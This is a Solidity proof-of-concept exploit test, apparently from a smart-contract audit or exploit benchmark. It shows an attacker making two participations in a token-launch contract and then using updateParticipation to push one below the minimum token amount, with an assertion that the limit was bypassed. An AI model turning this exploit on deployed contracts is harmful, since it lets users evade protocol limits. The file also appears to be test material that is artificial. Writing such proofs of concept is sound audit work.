// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_128_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        _setupLaunchGroup();

        uint256 minAmount = 500 * 10 ** launch.tokenDecimals();
        uint256 fundAmount = 2000 * 10 ** launch.tokenDecimals();

        vm.prank(user1);
        currency.transfer(attacker, fundAmount);

        bytes32 userId = keccak256("attacker-user");
        bytes32 p1 = keccak256("participation-1");
        bytes32 p2 = keccak256("participation-2");

        _participate(attacker, userId, p1, minAmount);
        _participate(attacker, userId, p2, minAmount);

        _updateParticipation(attacker, userId, p1, p2, minAmount - 1);

        ParticipationInfo memory info = launch.getParticipationInfo(p1);
        assertEq(info.tokenAmount, minAmount - 1, "minTokenAmountPerUser was not bypassed");
    }

    function _participate(address user, bytes32 userId, bytes32 participationId, uint256 tokenAmount) private {
        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: participationId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));

        vm.startPrank(user);
        currency.approve(address(launch), tokenAmount);
        launch.participate(request, signature);
        vm.stopPrank();
    }

    function _updateParticipation(
        address user,
        bytes32 userId,
        bytes32 prevId,
        bytes32 newId,
        uint256 newTokenAmount
    ) private {
        UpdateParticipationRequest memory request = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: user,
            tokenAmount: newTokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));

        vm.prank(user);
        launch.updateParticipation(request, signature);
    }
}
